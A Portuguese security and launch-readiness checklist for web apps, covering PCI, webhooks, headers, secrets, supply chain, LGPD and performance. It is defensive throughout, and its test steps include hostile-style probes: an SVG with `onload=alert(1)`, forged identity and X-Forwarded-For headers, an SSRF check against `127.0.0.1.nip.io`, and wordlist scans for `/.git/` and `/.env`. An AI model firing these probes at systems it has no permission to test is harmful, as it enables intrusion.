176. **Escopo PCI escrito** — uma página: o que passa pelos teus sistemas, o que fica no provedor, o que é tokenizado, qual questionário (SAQ) o provedor indica. Ferramenta de código não decide escopo PCI: valide com o adquirente/provedor.
262. **Saque de conta nova com carência, teto e titularidade** — recebedor novo espera antes do 1º saque; teto por janela que cresce com o histórico; a conta de destino está no MESMO CPF/CNPJ do KYC; trocar a conta de saque exige MFA e reinicia a carência. *Conta recém-aprovada saca acima do teto no dia 1 → recusado; conta de outro titular → recusada.*
263. **Cartão capturado em iframe do PSP — ou página monitorada** — os campos de cartão rodam num iframe do domínio do PSP (escopo SAQ A); se o SDK monta no TEU DOM, o escopo é SAQ A-EP: inventário de scripts justificado e integridade de cada um (PCI 6.4.3) + detecção de mudança (11.6.1; obrigatórios desde 03/2025). *DevTools → os inputs de cartão estão dentro de um iframe do PSP?* (D44 é não tocar no PAN; D176 é o escopo escrito; este é o controle que DECIDE o escopo.)
264. **QR Pix dinâmico, do servidor, com o nome do recebedor** `[BR]` — o QR/copia-e-cola nasce no servidor (txid, valor, expiração), nunca montado ou editável no cliente; a tela mostra o nome do recebedor que aparecerá no banco do pagador. *Adulterar o payload no DevTools e pagar em sandbox → a cobrança original não vira paga.*

### E. Bordas: API, webhooks, CORS, rate limit, headers
46. Webhook de entrada: HMAC sobre bytes crus, janela temporal, comparação em tempo constante, idempotência por event_id, fail-closed sem secret.
47. Webhook de saída: assinatura `t=,v1=`, retry com backoff, SSRF em duas cercas (A17). Como EMISSOR: rotação de segredo sem downtime (dois segredos válidos ao mesmo tempo) e timestamp na assinatura.
48. API: chave com escopos, 403 diz o escopo que falta, 401 idêntico para inexistente/revogada, revogação sem cache.
49. Erros com código estável + mensagem humana; nunca stack/SQL/mensagem crua do provedor.
50. **Validação de inputs** na borda (schema) e no banco (CHECK): inválido → 422 com o campo; nunca 500.
51. **Sanitização**: escape por padrão no front; allowlist em HTML dinâmico; nada de `dangerouslySetInnerHTML` com dado do usuário.
52. **CORS**: `*` só com auth 100% por header, documentado + guarda no CI contra cookie/`credentials:'include'`; com cookie, origem restrita.
53. **Rate limit em camadas**: por chave na API, por IP na borda, limites do auth — *estourar e ver 429*.
54. ⚠️ **Rate limit de borda NÃO conta arquivo estático**: expressão que exclui `/assets/`, imagens, fontes, bundles. Regra "todas as requisições" bloqueia visitante legítimo em página com muitas imagens (lição de campo §8). *Prova dupla: rolar a página inteira várias vezes sem 429 + rajada em rota dinâmica → 429.*
55. Headers: HSTS (sem preload até maduro), nosniff, frame-ancestors/X-Frame-Options, Referrer-Policy, CSP (ao menos report-only), Permissions-Policy. Report-Only com DATA para virar enforce (56% dos sites nunca viram); HSTS sobe o max-age aos poucos antes do preload.
56. Timeouts explícitos em toda chamada externa (o default infinito derruba tudo quando o terceiro engasga).
185. **Source maps fora de produção** — sem `.map` publicado e sem `sourceMappingURL` no bundle; senão qualquer um lê o código-fonte original no DevTools. Se precisar de map para rastrear erro, envie-o ao serviço de erros e não o publique. *`curl` no `.js` de produção → sem `sourceMappingURL`; `curl` no `.js.map` → 404; o build não gera `.map`.*
221. **Debug, stack trace e erro de SQL nunca em produção** — `NODE_ENV=production`, sem flag de debug; erro sem stack, SQL, caminho nem nome de tabela. *Forçar um 500 → só o código e a mensagem humana (E49).*
222. **Nada sensível servido pelo domínio** — `/.git/`, `/.env`, `*.zip`, `*.sql`, `*.bak`, `/backup`, `/swagger`, `/server-status`, `/phpinfo`, `/storybook`: tudo 404/403. *Wordlist curta (ffuf/dirsearch) → nenhum 200.*
223. **GraphQL com limites** `[API]` — introspection desligada em produção; limite de profundidade e custo; batching e aliases com teto. *Query de 15 níveis e batch de 100 → recusados.*
224. **SRI em script de terceiro** — todo `<script>`/`<link>` de CDN externa com `integrity` + `crossorigin`, ou o arquivo hospedado por você. *Listar as tags externas: todas com integrity, ou nenhuma externa.*
225. **Retry com backoff + jitter e circuit breaker** — integração externa repete só o idempotente, com backoff exponencial; após N falhas o circuito abre e a app degrada com aviso (E56 cobre só o timeout). *Mock de 503 do provedor → sem loop de retry, sem conexões presas.*
252. **Um content-type por endpoint** — endpoint que recebe JSON recusa `multipart/form-data` e `x-www-form-urlencoded` com 415, sem fallback de parser — é o desvio de parsing que engana o WAF. *O mesmo payload como multipart e como urlencoded → 415 nos dois.*
253. **Header de identidade do cliente morre no proxy** — o proxy/Worker SOBRESCREVE `X-Forwarded-For`, `X-Real-IP`, `X-User-*`, `X-Internal-*` e `CF-Connecting-IP` vindos do cliente, e remove headers internos da resposta. *Mandar `X-User-Id: admin` e `X-Forwarded-For: 127.0.0.1` → o log da origem mostra o IP real e nenhum header forjado.* (Irmão do A190, aplicado a identidade.)
254. **Rota sem o auth da plataforma tem auth próprio** — toda função com a verificação da plataforma desligada (ex.: `verify_jwt = false`) confere sozinha assinatura, segredo ou JWT ANTES de qualquer efeito; a lista dessas rotas é revisada. *Grep da lista + uma chamada sem a credencial própria em cada → NENHUM efeito (a resposta certa varia: 401, 403 ou 2xx que descarta, conforme o protocolo do provedor).*

### F. Segredos, dependências e cadeia de suprimento
57. Segredos só em env/secret store, nunca no código; código sem fallback de segredo hardcoded.
58. Escopo mínimo por credencial (por projeto/zona/permissão, expiração, IP-lock quando der).
59. Rotação provada: nova → consumidores → **a velha morre (401)**.
60. Secret scanner no CI com teste-sabotagem (planta segredo fake → CI falha).
61. **Dependências atualizadas e auditadas**: audit de produção = 0 high, step fail-closed no CI, Dependabot/Renovate.
62. Remover dependências sem uso (`depcheck`/`knip`).
63. Imports de edge/Deno pinados (lock). Só fonte imutável (`jsr:`/`npm:` com versão exata); nunca `raw.githubusercontent.com`.
64. Licenças de dependências, fontes e imagens compatíveis com uso comercial.
184. **Contas dos provedores com 2FA, tokens revisados** — toda conta que controla produção (git, hospedagem, banco, DNS/CDN, e-mail, pagamento, KYC, IA) com 2FA, de preferência exigida na organização; token de API com escopo mínimo e sem token parado há mais de 90 dias. *A tela de segurança de cada conta, datada, e a lista de tokens com "último uso".*
186. **Prefixo público nunca em segredo** — `VITE_`, `NEXT_PUBLIC_`, `EXPO_PUBLIC_`, `PUBLIC_`, `REACT_APP_` mandam a variável para o bundle do navegador. Só URL, chave publicável e chave pública podem ter esse prefixo. *Lista das variáveis com prefixo público × allowlist; nome com SECRET/SERVICE/PRIVATE/TOKEN/PASSWORD reprova.* E `loadEnv(mode, cwd, '')` com prefixo vazio no vite.config joga TODAS as env no bundle.
226. **Pacote sugerido pela IA conferido (slopsquatting)** — nome exato, repositório oficial, idade, mantenedor e downloads, antes de instalar (≈20% das referências de pacote em código gerado não existem; o nome inventado vira alvo). *No PR da dependência: link do repositório e data de criação do pacote.*
227. **Lockfile, `npm ci` e scripts de instalação sob controle** — lockfile commitado; build com `npm ci`/`--frozen-lockfile`; `postinstall` de dependência desligado (`ignore-scripts=true`) ou em allowlist. *CI falha com lockfile divergente; `.npmrc` conferido.*
228. **GitHub Actions endurecido** — `permissions: contents: read` por padrão; action de terceiro fixada por SHA; sem `pull_request_target` rodando código do PR; título de PR/branch nunca interpolado em `run:`. *`zizmor` no repositório → zero high.*
229. **Agente de código sem a chave de produção** — Claude Code, Cursor e afins com credencial de dev/staging, sem escrita em produção; "pular permissões" desligado em repositório compartilhado; configs de agente (`.cursor`, `.claude`, MCP) de repositório alheio lidas ANTES de abrir com agente. *O env do agente aponta para staging; comando destrutivo exige aprovação.*
230. **Segredo colado em chat de IA é segredo vazado** — chave que passou por conversa com IA, ticket ou chat da equipe é rotacionada. *Registro de rotação com data.*
231. **Container e IaC** `[SELF]` — imagem mínima e atualizada, processo não-root, imagem escaneada; Terraform/K8s com scanner e limite de recurso. *`trivy image` sem CRITICAL; `whoami` no container ≠ root.*
249. **Segredo do cofre não vira texto legível no caminho** — segredo lido para HTTP de dentro do banco não fica legível em `net.http_request_queue.headers`, no comando de `cron.job`, em `cron.job_run_details` nem no log de statements — e os roles da API NÃO leem essas tabelas. *`has_table_privilege('authenticated','net.http_request_queue','select')` = false; `select command from cron.job` sem token.*
255. **Runtime com permissão fina** `[SELF]` — sem `-A`/`--allow-all`, `--allow-run` ou `--allow-ffi`; `--allow-read`/`--allow-write` restritos a caminhos, sem symlink para fora. *O comando de start não tem `-A`; `find <pasta> -type l` não sai da pasta.*
256. **Quarentena de dependência nova** — o gerenciador não instala versão publicada há menos de 1 dia (`minimumReleaseAge` no pnpm, `min-release-age` no npm); exceções listadas e justificadas. *Instalar uma versão publicada hoje → bloqueado.* (F227 é lockfile e scripts; este é a janela.) Trade-off: atrasa também a correção urgente — registre a exceção e quem decide.

### G. Infra, TLS, DNS, e-mail
65. **HTTPS/TLS em tudo**: TLS ≥ 1.2, Full (strict), Always-HTTPS, HSTS.
66. CAA no DNS, DNSSEC.
67. E-mail: SPF, DKIM, DMARC em progressão none → quarantine → reject. `p=none` é só monitoramento — nenhuma política é aplicada (RFC 7489): data marcada para quarantine → reject.
68. Preview/staging com `noindex` e sem dados reais; domínio de produção separado.
69. Proteção de borda: WAF, bloqueio geográfico de admin quando faz sentido, modo "under attack" conhecido.
70. Recursos de "otimização" da CDN conferidos um a um (Rocket Loader, minify, Early Hints, Speed Brain, Bot Fight): **medir o efeito no navegador real** — alguns injetam script de 100–300 ms ou quebram JS.
182. **A borda não é contornável** — o domínio do provedor (`*.vercel.app`, `*.pages.dev`, IP da origem) redireciona para o domínio protegido ou só aceita tráfego da CDN; e o que **não** passa pela borda (ex.: a API do banco chamada direto pelo navegador) está escrito, com a proteção própria dele. *`curl -I` no domínio do provedor → redirect, não 200.*
183. **Cache não serve resposta privada** — dado de usuário logado nunca vai para cache compartilhado: resposta autenticada ou com dado financeiro sai com `Cache-Control: private, no-store`; nenhuma regra de cache da CDN pega rota dinâmica. *`cf-cache-status`/`x-vercel-cache` nas rotas autenticadas = BYPASS/DYNAMIC; duas contas pedindo a mesma URL recebem corpos diferentes.*
232. **Subdomain takeover** — nenhum CNAME/A apontando para serviço apagado (projeto da Vercel, bucket, app do Heroku): quem recriar o recurso assume o subdomínio e herda cookies do domínio pai. *Listar todos os registros DNS e abrir cada um → nenhum "project not found"/"NoSuchBucket".*
233. **Painel de ferramenta de terceiro fechado** — n8n, pgAdmin, Grafana, Metabase, Portainer e afins fora da internet pública ou atrás de SSO/VPN, nunca com senha padrão. Inclui TÚNEL de dev (ngrok, LocalXpose, cloudflared) esquecido aberto: ele põe o serviço local na internet com URL pública. *Varrer subdomínios e portas → nenhum painel sem autenticação forte; perguntar à equipe que túneis usa.*
234. **Bucket privado por padrão, sem listagem, URL assinada** `[UP]` — arquivo de usuário em bucket privado, sem listagem, acesso por URL assinada curta; público só o que é de fato público, em bucket separado (P160 é a cota; este é a visibilidade). *Listagem com a chave anon → negada; URL assinada de 1 h morre em 1 h.*
235. **`security.txt` e divulgação responsável** — `/.well-known/security.txt` com contato e política, e um e-mail de segurança que alguém lê. *`curl` → 200 em `text/plain` de verdade (não o fallback do SPA); e-mail de teste respondido.*

### H. Operação
71. **CI verde obrigatório** na main: typecheck, lint, testes, audit, secret scan.
72. Deploy reproduzível (push → build) e **rollback** de deploy em 1 clique, ensaiado.
73. **Migrations versionadas**, revisadas, forward-only com migration corretiva como "rollback"; registradas na tabela de migrations.
74. **Backups automáticos fora de máquina pessoal** (CI agendado/serviço gerenciado), criptografados, com retenção, alerta de falha e **ensaio de restauração** com contagens batidas contra o vivo. *Backup que depende de PC ligado não é automático.*
75. Cópia em segundo lugar (3-2-1 mínimo).
76. **Logs seguros**: sem segredo, sem senha, sem PII desnecessária; retenção definida; acesso restrito.
77. Monitoramento: uptime externo, sentinela de erro (Sentry ou similar), alertas de segurança por canal independente — *disparar 1 evento e cronometrar*.
78. Observabilidade de lentidão: p95/p99 por rota, requests lentos rastreados (OpenTelemetry/logs de gateway).
79. **Runbook de recuperação** de 1 página por cenário (banco perdido, deploy ruim, credencial vazada, DNS), cada passo ensaiado.
80. **Resposta a incidentes em 5 fases**: detectar → conter → erradicar → recuperar → aprender (postmortem sem culpa vira issue). Registro de incidentes, inclusive os não comunicados.
81. **Comunicar os afetados**: modelo de comunicação à ANPD e aos titulares pronto `[BR]` — prazo de **3 dias úteis** (Res. CD/ANPD 15/2024) para incidente com risco relevante. No Brasil: ANPD e titulares em 3 dias úteis, complemento em 20 (Res. CD/ANPD 15/2024); comunicado preliminar pronto.
82. Crons: idempotentes, com marca d'água (olham só o que mudou), varredura completa periódica como rede de segurança, e a marca só avança sem falha.
83. Gates e dependências externas revisados: provedor trocado/banido = gates antigos cancelados por escrito.
236. **Backup que não morre com a credencial de produção** — credencial separada, de preferência imutável (object lock/retenção); restauração completa ensaiada em banco limpo, com data (H74/H75 cobrem existir; este cobre sobreviver). *Apagar o backup com a credencial de produção → negado; última restauração < 90 dias.*
237. **Modelo de ameaças de uma página por fluxo crítico** — login, pagamento, upload, agente de IA: quem ataca, o que dá errado, qual ponto cobre cada risco (STRIDE). *`threat-model.md` datado no repositório.*
268. **Teto de gasto em todo serviço cobrado por uso** — IA, serverless, SMS, e-mail e banco com limite de gasto ou alerta NO PAINEL do provedor, e chave separada por ambiente (*denial-of-wallet*; o Q163 limita por usuário, este protege a conta inteira, inclusive contra chave vazada). *Print do limite em cada provedor + um alerta de teste disparado.*
269. **O plano de cada provedor permite uso comercial** — hospedagem, banco, e-mail e IA em plano cujos termos permitem o uso comercial e o volume esperado (ex.: o plano gratuito da hospedagem costuma proibir). *Tabela provedor → plano → cláusula → link.*

### I. Performance — front-end
84. Skeleton/placeholder enquanto carrega (sem tela em branco).
85. Imagens em WebP/AVIF, com `width`/`height` fixos (CLS) e tamanho adequado ao uso.
86. Lazy load de tudo fora da tela; `fetchpriority=high` só no LCP.
87. Sequências de quadros/animações pesadas: carregar perto do viewport, passo de quadros, `onerror` com 1 retentativa e fallback para o quadro mais próximo (nunca laço).
88. `content-visibility: auto` + `contain-intrinsic-size` em seções longas abaixo da dobra (derrubou TBT de 2.180 → 538 ms em campo).
89. Fontes self-hosted, `woff2`, `font-display: swap`, poucos pesos, preload só da principal.
90. CSS de build (Tailwind CLI/PostCSS), nunca CDN de runtime em produção.
91. Code splitting por rota; tree-shaking; JS de terceiros com `defer`/após o load.
92. Scripts de terceiros (chat, pixel, analytics) carregados depois da página e inventariados.
93. Debounce em busca/autocompletar.
94. Evitar chamadas duplicadas (cache de query/SWR, dedupe).
95. Requests independentes em paralelo (`Promise.all`), não em série.
96. UI otimista onde a ação é reversível.
97. Streaming token a token em respostas de IA `[IA]`.
98. Virtualizar listas longas.
99. Evitar re-renders desnecessários (memo, estado local, seletores).
100. SSR/SSG para páginas públicas de conteúdo (SEO + LCP).
101. Arquivos estáticos via CDN com cache longo + hash no nome; compressão Brotli/Gzip ativa.
102. **Medir em celular lento e rede fraca** (Lighthouse mobile + throttling) e **RUM** (velocidade dos usuários reais).
103. Metas: LCP < 2,5 s, TBT < 300 ms (INP < 200 ms), CLS < 0,1, peso inicial < 500 KB, requisições iniciais < 50.
240. **A imagem do LCP carrega primeiro** — o elemento do LCP com `fetchpriority="high"`/preload e NUNCA `loading="lazy"`; `preconnect` nas origens críticas (o "lazy em tudo" do I86 atrasa justamente o LCP). *Lighthouse sem "LCP image was lazily loaded".*
241. **Sem vazamento de memória na SPA** — listener, `setInterval`, observer e assinatura de realtime limpos no desmonte. *20 navegações com o Memory aberto → o heap volta após o GC (heurística: registre método e repetições, não é prova determinística).*
242. **HTTP/3 na borda** — QUIC ligado na CDN (ajuda principalmente em rede móvel instável). *DevTools → Protocol = `h3` diz que está LIGADO; se o ponto importa, meça o ganho com e sem (I102).*
266. **Service worker auditado** `[PWA]` — `importScripts` só de origem fixa aprovada (nunca montado com query string ou storage); o `/sw.js` sai com CSP própria (`script-src 'self'`); nada sensível no Cache API; SW antigo desregistrado; o logout apaga os caches do usuário. *`curl -I /sw.js` → CSP presente; Cache Storage sem dado do usuário depois do logout.*
267. **Web Push preso à sessão** `[PWA]` — inscrição guardada por navegador e ligada à sessão; o logout apaga a inscrição e o servidor para de enviar; endpoint de inscrição com CSRF; texto da notificação sem dado sensível (aparece na tela bloqueada); a chave VAPID privada só no servidor. *Inscrever, deslogar e disparar → nada chega naquele navegador.*

### J. Performance — back-end e banco
104. `pg_stat_statements`: top consumidores identificados antes de otimizar.
105. `EXPLAIN (ANALYZE, BUFFERS)` antes e depois de cada índice.
106. Índice em toda FK usada em join e em todo filtro/ordenação de listagem; parcial quando o filtro é fixo.
107. N+1 caçado no log (contagem de queries por request), resolvido com join/`in()`/select aninhado.
108. Buscar só as colunas necessárias (sem `select *` em lista).
109. Paginação em toda lista que cresce; **keyset/cursor** em vez de OFFSET grande.
110. Pool de conexões (pooler) e limites de conexão conhecidos.
111. Servidor/funções na mesma região do banco.
112. Tarefas lentas em fila de jobs (e-mail, webhooks, relatórios), com retry e dead-letter.
113. Cache (Redis/KV/HTTP) **só com estratégia de invalidação escrita antes**.
114. Transações de dinheiro curtas (mínimo dentro do lock).
115. Balanceamento/escala horizontal planejado (ou o limite do plano serverless conhecido).
243. **Cold start medido e enxuto** — p95 da primeira chamada de cada função crítica (após 15 min parada) dentro da meta; import pesado sob demanda. *Medir cada função crítica fria.*
244. **Timeouts do Postgres e saúde do banco** — `statement_timeout` e `idle_in_transaction_session_timeout` por role (anon/authenticated curtos); bloat e autovacuum das tabelas grandes acompanhados. *`select pg_sleep(30)` com a role da app → cortado; `pg_stat_user_tables` com autovacuum recente.*
245. **Teste de carga do fluxo crítico antes do lançamento** — cadastro → ação principal → pagamento no k6/Artillery, com meta de p95 e erro (J115 é conhecer o limite; este é medir). *Carga esperada ×3 → p95 na meta, erro < 1%.*
251. **Política de RLS que não derruba o banco** — colunas usadas nas políticas indexadas; função chamada como `(select auth.uid())` (avaliada uma vez); política com `TO authenticated`; junção por linha reescrita como `in (select …)`. *`explain analyze` com o role e o claim: "Rows Removed by Filter" baixo e tempo na meta.*

### K. LGPD e Marco Civil `[BR]`
> Os pontos legais (K e L) são **sinais para revisar** com advogado ou contador, não conclusão jurídica automática: prazos, bases legais e encarregado dependem do contexto.
116. **Política de Privacidade** publicada, datada, batendo com o que o sistema faz.
117. **Base legal por tratamento** (art. 7º; art. 11 para dado sensível/biometria).
118. **Finalidade documentada** de cada dado coletado — ROPA (art. 37): dado → base legal → finalidade → retenção → quem acessa → operador.
119. **Minimização**: pedir só o necessário; revisar cada formulário campo a campo.
120. **Direitos dos titulares** (art. 18): acessar, corrigir, portar (download dos próprios dados), excluir, revogar consentimento — com fluxo real no produto.
121. **Prazo de retenção** decidido por escrito (logs, notas fiscais, contas inativas) + expurgo automático; apagar também no provedor externo o que já foi consumido (ex.: documentos de KYC depois da verificação).
122. **Contratos com operadores** (DPA) com cada fornecedor que toca dado pessoal; cláusulas de **transferência internacional** (art. 33); provedor de IA sem treinar com dado do cliente.
123. **Encarregado (DPO)** nomeado e contato publicado.
124. **Marco Civil art. 15** `[PJ]`: guardar **registro de acesso (IP + data/hora) por 6 meses**, sob sigilo, com expurgo — *medir: existe tabela, ela recebe linha no login, expurgo provado*.
125. Política de cookies + **banner aceitar/recusar** com recusa tão fácil quanto aceitar `[MKT]`.
126. Inventário de terceiros: o que cada pixel/analytics/chat coleta, e se carrega antes do consentimento `[MKT]`.
127. Criptografia de dados sensíveis: em trânsito (TLS), em repouso (disco do provedor), credenciais com hash; dado proibido/desnecessário = não guardar.
128. Auditoria de conformidade periódica (LGPD, CDC, Marco Civil, políticas internas) com data.
265. **Política de segurança cibernética escrita** `[PAG]` `[BR]` — aprovada pela direção, com objetivos, controles, classificação de dados, critério de incidente relevante e registro de incidentes (Res. BCB 85/2021: obrigatória SÓ para instituição autorizada pelo BCB; para as demais é referência — nunca a apresente como obrigação legal de todo app). *O documento com data e versão + o registro de incidentes.*

### L. Consumidor, CDC e confiança `[B2C]` (e quase sempre também B2B)
129. **Termos de Uso** publicados e datados; aceite registrado.
130. **Identificação do fornecedor** (Decreto 7.962/13): razão social, CNPJ, endereço/cidade, contato — no rodapé e nos Termos.
131. Regras de **reembolso e cancelamento** claras, com formulário que pergunta o motivo; arrependimento de 7 dias em compra online.
132. **Cancelamento de assinatura** tão fácil quanto contratar `[REC]`.
133. **Cobranças transparentes**: preço e taxas visíveis antes de pagar, sem taxa escondida; **aviso antes de cobrar** (renovação, fim de trial) `[REC]`.
134. Sem **dark patterns** (botão de recusa escondido, checkbox pré-marcado, urgência falsa).
135. Interface sem elementos inúteis/enganosos.
136. **Não prometer o que o app não entrega**: cada afirmação da landing auditada contra o produto real (ou marcada como "em breve"/"pré-lançamento").
137. Avaliações e depoimentos só reais (sem fabricados).
138. **Deixar claro onde usa IA** (o usuário sabe quando fala com IA e o que ela faz com os dados) `[IA]`.
139. Link para sair da lista de e-mails em toda comunicação de marketing `[MKT]`.
140. Canal de contato/suporte funcionando (e-mail recebe de verdade — testar).

### M. Acessibilidade
141. Texto alternativo em imagens importantes; decorativas com `alt=""`.
142. Contraste AA (4,5:1 texto normal) — *medir a cor real, não a do design*.
143. Navegação só por teclado, foco visível, ordem lógica.
144. Labels em todo input, mensagens de erro associadas, `lang` na página.
145. Lighthouse A11y ≥ 95 e axe sem violação séria nas páginas públicas e no fluxo de pagamento.

### N. Qualidade de código e processo
146. **SonarQube**: 0 vulnerabilidades reais, 0 hotspots não revisados, bugs de produção triados (§6). Rode DOIS analisadores: um deixa passar o que o outro pega, e teste verde não implica segurança (os dois medidos em código gerado por IA).
147. **Testes de segurança** automatizados (sabotagem/adversariais) + teste de contrato da API re-rodável.
148. **Revisão de código** de toda mudança (humano ou IA revisora) antes da main.
149. **Gestão de vulnerabilidades**: todo achado vira issue com dono, prazo e prova; re-scan após cada lote.
150. Typecheck estrito e lint sem erro no CI.
238. **DAST e fuzzing de API no CI contra staging** — ZAP baseline/Nuclei + fuzzer guiado pelo OpenAPI (Schemathesis/RESTler) a cada deploy de staging; achado high bloqueia. *Sabotagem: endpoint que devolve stack trace → o job falha.*
239. **Matriz de autorização testada automaticamente** — para cada rota × papel (anon, usuário A, usuário B, admin), o status esperado; rota nova sem linha na matriz falha o teste. *Sabotagem: remover o check de dono de uma rota → o teste quebra.*

### P. Upload de arquivos `[UP]`
156. **SVG com script** — SVG pode carregar `<script>`/`onload`: fora da allowlist de MIME, ou sanitizado no servidor antes de aceitar. *Enviar SVG com `onload=alert(1)`: recusado.*
157. **Zip bomb** — arquivo compactado (zip, gz, docx, xlsx) que de 42 KB vira 100 GB: limitar o tamanho **descompactado** e o número de entradas, abortando no meio. *Se o app não aceita compactado: N/A pela allowlist.*
158. **Imagem gigante** (ex.: 20.000 px num arquivo de 1 MB) — derruba quem processa (servidor) ou quem exibe (navegador do comprador): ler as dimensões pelo cabeçalho e recusar acima de N megapixels antes de decodificar; redimensionar para o máximo útil.
159. **EXIF/GPS nas fotos** — foto de celular carrega a localização (caso do app Tea): reexportar a imagem (canvas → WebP/JPEG) ou limpar o metadado antes de publicar. *Upload de foto com GPS: o arquivo público não tem `Exif` nem o tag 0x8825.*
160. **Teu armazenamento como CDN grátis** — bucket público sem teto: cota de quantidade e de bytes por usuário (policy que conta os objetos da pasta) e nada de servir arquivo arbitrário para hotlink de terceiros.
161. **PDF/HTML de phishing no teu domínio** — arquivo público servido do teu domínio vira página de login falsa: allowlist de MIME estrita, `Content-Disposition: attachment` para documento, servir de domínio separado (ex.: o do storage) e nunca HTML do usuário.
162. **MIME real, não o declarado** — o `Content-Type` do upload é do cliente; validar pelos magic bytes quando o arquivo é processado, e servir sempre com `nosniff`.

### Q. Abuso por usuário comum (não é invasão, é conta legítima usando mal)
163. **IA em loop a noite inteira** `[IA]` — cota por usuário (por hora **e** por dia) e teto de custo global; estourou → resposta degradada (escala para humano), nunca 500. *Rajada de mensagens: a N+1 cai na cota.*
164. **Pedir o código/link de login 10 mil vezes** — limite de **envio** (intervalo mínimo por usuário + teto por IP), distinto do limite de **tentativa**. Cuidado com teto GLOBAL de e-mails do provedor (ex.: 30/h no projeto inteiro): vira negação de serviço para todos — ajustar antes de abrir ao público.
165. **Teu chat como proxy da IA dele** `[IA]` — endpoint de IA exige login, fica no escopo do produto (prompt + filtro de saída), `max_tokens` curto e sem repassar parâmetros do cliente (modelo, temperatura, system prompt). (Em 2026, 33% dos vazamentos de credencial de IA eram proxy sem autenticação.)
166. **Colar um livro inteiro** `[IA]` — limite de tamanho da entrada (caracteres) e do histórico enviado; recusa com mensagem clara.
167. **Trial infinito** `[REC]` — um teste grátis por pessoa, com o **mínimo de dado**: prefira a impressão do cartão que o provedor de pagamento já devolve a guardar CPF só para isso; fingerprint de dispositivo é dado pessoal (base legal + aviso na Política). E-mail descartável não basta para impedir.
168. **"Perdi o sinal depois de pagar"** `[PAG]` — a confirmação vem do **webhook no servidor** (+ consulta ativa ao provedor), nunca do redirect do navegador; a tela de sucesso lê o estado do banco.
169. **Login social que esconde o e-mail** ("Entrar com a Apple" → relay) — identificar a conta pelo **ID do provedor** (`sub`), nunca pelo e-mail; e-mail é contato, não chave.

### O. Produto e negócio (recomendação — não bloqueia o GO)
151. Onboarding guiado no primeiro acesso.
152. Benchmark de concorrentes (preço, oferta, reclamações dos clientes deles).
153. Estrutura comercial que casa com o ticket (low/médio/high).
154. Canal de aquisição definido (prospecção, indicação, influência).
155. Fluxo de agentes por função (desenvolve, revisa, testa) no desenvolvimento.

---

## 5. Padrões técnicos de referência (o "como")

### 5.1 Postgres/Supabase — autorização
```sql
-- quem executa cada função (tire o filtro prosecdef para ver as INVOKER também)
select p.proname, p.prosecdef,
       has_function_privilege('anon', p.oid, 'execute') as anon,
       has_function_privilege('authenticated', p.oid, 'execute') as auth,
       p.proconfig  -- search_path fixo aparece aqui
from pg_proc p join pg_namespace n on n.oid = p.pronamespace
where n.nspname = 'public';

-- tabelas sem RLS
select relname from pg_class c join pg_namespace n on n.oid = c.relnamespace
where n.nspname = 'public' and c.relkind = 'r' and not c.relrowsecurity;
```
- `revoke all on function f from public, anon;` para tudo que não é superfície pública declarada; a lista de "públicas por design" vira baseline vigiado no CI.
- Prova do deny: sessão do usuário lê 0 linhas e service lê a linha (positivo + negativo).

### 5.2 Webhooks
- Entrada: HMAC sobre os bytes crus, antes de qualquer parse; janela ±300 s com timestamp dentro do material assinado; comparação em tempo constante; grava o evento antes de processar; replay do mesmo `event_id` = no-op; 2xx rápido.
- Saída: `t=<unix>,v1=<hmac>`, nunca segue redirect, SSRF em duas cercas. Prova canônica: cadastrar `https://127.0.0.1.nip.io/x` → `last_error` "rede privada" com zero fetch, enquanto destino legítimo recebe 200 no mesmo minuto.

### 5.3 Autenticação — alerta de troca de senha sem hook nativo
Cron por fingerprint: compara `sha256(hash_da_senha)` com a última impressão conhecida; com marca d'água (só usuários alterados desde a última passada) + varredura completa de hora em hora.

### 5.4 Backup sem depender de máquina pessoal
- CI agendado (ex.: GitHub Actions) rodando `pg_dump -Fc` com o **mesmo major** do servidor.
- Supabase: conexão direta é só IPv6 e os runners não têm IPv6 → usar o **session pooler** (porta 5432), nunca o transaction pooler (6543) para `pg_dump`.
- Criptografar com a chave pública no repo (a privada fica só com o dono); artifact com retenção; sanidade (tamanho mínimo + `pg_restore --list` acha tabela vital); falha do job = alerta.
- Ensaio trimestral: restaurar num Postgres limpo e bater contagens das tabelas vitais com o vivo.

### 5.5 Rate limit de borda (Cloudflare)
```
(not starts_with(http.request.uri.path, "/assets/") and not starts_with(http.request.uri.path, "/brand/")
 and not starts_with(http.request.uri.path, "/landing/") and not starts_with(http.request.uri.path, "/bundle/"))
```
Ajuste os prefixos ao projeto (meça quais pastas a página realmente pede). Prova: página inteira rolada várias vezes sem 429 + rajada em rota dinâmica → 429.

### 5.6 Registro de acesso (Marco Civil art. 15)
Tabela fechada (RLS sem policy, revoke de anon/authenticated) com `user_id`, `ip inet`, `evento`, `ocorrido_em`; sem user-agent (minimização). Fonte no Supabase: `auth.sessions` (`ip`, `created_at`, `refreshed_at`) copiada por cron com marca d'água antes que a sessão suma; expurgo em 6 meses + margem. `auth.audit_log_entries` pode estar vazia — meça antes de confiar.

### 5.7 Rito de migration
- Arquivo sem `begin/commit`; pré-condição que EXIGE o estado esperado (md5 do corpo vivo das funções tocadas); mudança mínima; prova de ida e volta dentro de subtransação revertida (fixtures morrem no rollback); registro na tabela de migrations.
- Aplicar **byte a byte do arquivo** (ex.: `psql -1 -f` num container `postgres:<major>`), nunca colando/retranscrevendo — terminais corrompem UTF-8.
- Commit que espera o apply vai para branch de backup remoto; main só depois do apply.

### 5.8 Performance — onde olhar primeiro
1. `pg_stat_statements` (crons por minuto costumam dominar — resolver com marca d'água).
2. Lighthouse mobile em produção, mediana de 3 → o diagnóstico manda (LCP, TBT, CLS).
3. **Antes de culpar decodificação/blur/imagem, faça o profile**: TBT alto muitas vezes é layout do documento inteiro → `content-visibility`.
4. Página com centenas de requisições: lazy por viewport e passo de quadros (9,6 MB/404 req → 214 KB/16 req em campo).

---

### 5.9 A bateria em camadas (o que roda a cada mudança)

Teste solto não segura auditoria: o que segura é a bateria inteira, em camadas, rodando no CI a cada push. Camadas de referência (de um produto real que chegou ao fim do pente-fino com ~8.000 testes de unidade/comportamento em ~420 arquivos — o tamanho não é a meta; a meta é cada comportamento de segurança ter um teste que reprova sem ele):

1. **Unidade e comportamento**: a suíte da aplicação (front, edges com o HTTP mockado NA BORDA, funções puras) + typecheck estrito (`noUncheckedIndexedAccess`).
2. **Guardas (checks)**: scripts que MEDEM artefatos e falham o CI — a superfície anon enumerada das migrations e conferida contra a declarada, as promessas da landing contra o produto real, docs com data e receita de verificação, o conjunto de deploy, os tipos das edges. Guarda mede; não explica em prosa.
